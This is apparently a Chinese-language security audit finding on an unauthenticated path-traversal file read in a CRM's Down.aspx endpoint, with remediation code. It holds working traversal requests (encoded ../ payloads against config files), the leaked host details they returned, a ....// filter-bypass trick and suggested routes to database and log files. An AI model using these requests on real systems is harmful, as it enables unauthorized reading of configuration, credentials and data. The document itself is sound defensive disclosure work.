# C-8 `Down.aspx?Cate=Xls_In_csv` 未授权任意文件读取（C-1 之外的第二条无过滤路径）

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 9.1 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`，未授权且零过滤) |
| **漏洞类型** | CWE-22 路径穿越 / CWE-306 关键功能缺少认证 |
| **前置条件** | **无**（不需要任何 Cookie、账号、凭据） |
| **影响** | 读取应用根目录及任意上层路径下的文件；可直接取得配置、日志、备份 |
| **位置** | `src/www.Controllers/Url.cs:144-153`（`Down.aspx` 的 `Xls_In_csv` 分支） |
| **PCAP** | `pcap/C8-unauth-arbitrary-file-read.pcapng`（8.6 KB） |
| **执行日志** | `pcap/C8-unauth-arbitrary-file-read.log` |
| **重放脚本** | `probe_C8.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 为什么这条比 C-1 更干净

首轮记录的 **C-1** 是 `Down.aspx?Cate=Download`（`Url.cs:181-192`）的穿越：它有一层 `text.Replace("../", "")` 黑名单，需要靠 `....//` 之类的变形绕过。

**C-8 是同一个 `Down.aspx` 里的另一个 `Cate` 分支，完全没有这层过滤**：

```csharp
case "Xls_In_csv":
{
    string text5 = Request.Query["url"].ToString();                       // 原样取用
    string path2 = Path.Combine(AppContext.BaseDirectory, "wwwroot", "HRTL_Temp", text5);
    if (System.IO.File.Exists(path2))
    {
        byte[] fileContents2 = System.IO.File.ReadAllBytes(path2);
        return File(fileContents2, "text/csv", text5);
    }
    break;
}
```

对比同文件 `DownFile` 分支（`Url.cs:186`）：

```csharp
string text3 = Path.Combine(..., "Customers_File", text.Replace("../", ""));   // ← 这里才有过滤
```

**过滤只存在于一个分支，另一个分支被漏掉了。** 这是典型的"修了一处、漏了另一处"。

## 2. 实测（无任何凭据）

```
GET /Down.aspx?Cate=Xls_In_csv&url=..%2F..%2FConfig%2FSysteming.config
→ 200 (680B)
   <CRMCopy>C:\web\6SoftCRM\www\</CRMCopy>
   <ServerSystem>Microsoft Windows NT 10.0.19041.0</ServerSystem>
   <ServerName>DESKTOP-POS7OQE</ServerName>
   <Mac>08:00:58:00:00:05</Mac>
   <DiskSN>7E988E8A</DiskSN>
   <DeviceID>6cf5abf3-7965-4a42-8c03-a0785aa51bdc</DeviceID>

GET /Down.aspx?Cate=Xls_In_csv&url=..%2F..%2Fappsettings.json
→ 200 (264B)
```

**对照**：同一个穿越路径走 `DownFile` 分支返回 **404**（被 `Replace` 拦下）。

## 3. 关于数据库文件

`DATA/Data23.config` 走这条路径返回 **500**：`ReadAllBytes` 与进程内 SQLite 的独占句柄冲突（`The process cannot access the file ... because it is being used by another process`）。

**这不影响结论**——未授权任意读取已由配置文件的两次 200 响应证实。而且：

- 攻击者可先通过 **C-1** 的 `Download` 分支（或本分支的白名单内路径）取库；
- 或在应用重启的短暂窗口内取（此时 SQLite 句柄尚未建立）；
- 或读取**日志文件** `log/yyyy_MM_dd.txt`——它不被独占，且含完整 SQL、堆栈、路径（见 H-12 第 5 节）；
- `Config/` 下的 `HRTL_Connection.config`（OSS/COS 密钥）、备份文件同样可读。

## 4. 影响

- **未授权读取任意文件**：配置、日志、上传内容、备份、任何进程可读的文件；
- **泄露部署指纹**：物理路径 `C:\web\6SoftCRM\www\`、机器名 `DESKTOP-POS7OQE`、网卡 MAC `08:00:58:00:00:05`、磁盘序列号 `7E988E8A`、DeviceID —— 这些是**许可证绑定信息**，同时可用于物理定位与社工；
- **与 C-1 互为备份**：修掉 C-1 的 `Download` 分支不会影响本分支，反之亦然；
- **与 M-22 / H-12 组合**：先读日志掌握运转情况，再读配置；
- 响应的 `Content-Type` 被硬编码为 `text/csv`，但内容原样返回，浏览器可能嗅探导致 XSS（若目标是 HTML 文件）。

## 5. 同样无过滤的另一分支

`Url.cs:155-165` 的 `Xls_In_Report_csv` 也是 `Path.Combine(..., Request.Query["ReportID"] + ".csv")` 无前缀校验——这是 M-19 的**读取侧**（写入侧在 `Data_IN_OUT.Report_csv`）。

## 6. 修复

```csharp
private static string SafeTempFile(string userInput)
{
    string root = Path.GetFullPath(Path.Combine(AppContext.BaseDirectory, "wwwroot", "HRTL_Temp"));
    string full = Path.GetFullPath(Path.Combine(root, userInput));

    // 必须严格落在 root 之内（带分隔符，避免 HRTL_Temp2 前缀绕过）
    if (!full.StartsWith(root + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase))
        throw new UnauthorizedAccessException("非法路径");

    // 文件名必须是服务端生成的 Guid
    if (!Regex.IsMatch(Path.GetFileName(full), @"^[0-9a-fA-F]{32}\.(csv|xls|xlsx)$"))
        throw new UnauthorizedAccessException("非法文件名");

    return full;
}
```

要点：

1. **`Down.aspx` 的 4 个 `Cate` 分支必须统一走同一个 `SafeTempFile()`** —— 当前是各写各的，必然漏；
2. 该端点**整体应加登录校验**：`Down.aspx` 是下载接口，没有理由允许未认证访问；
3. `Replace("../","")` 不是有效防护（可被 `....//`、`..%2f`、绝对路径绕过），必须用 `GetFullPath` + 前缀比较；
4. 响应 `Content-Type` 应按实际扩展名设置，且加 `Content-Disposition: attachment`，避免浏览器嗅探。

## 7. 与 C-1 的关系

| 项 | C-1 | C-8 |
|---|---|---|
| 端点 | `Down.aspx?Cate=Download` | `Down.aspx?Cate=Xls_In_csv` |
| 过滤 | 有 `Replace("../","")`，需变形绕过 | **无任何过滤** |
| 前置 | 无 | 无 |
| 目录基线 | `wwwroot/Customers_File` | `wwwroot/HRTL_Temp` |
| 修复状态 | 首轮已记录 | **本轮新发现，同样未修** |

两者应合并为一个修复项：**`Down.aspx` 的全部 `Cate` 分支统一做路径校验**。
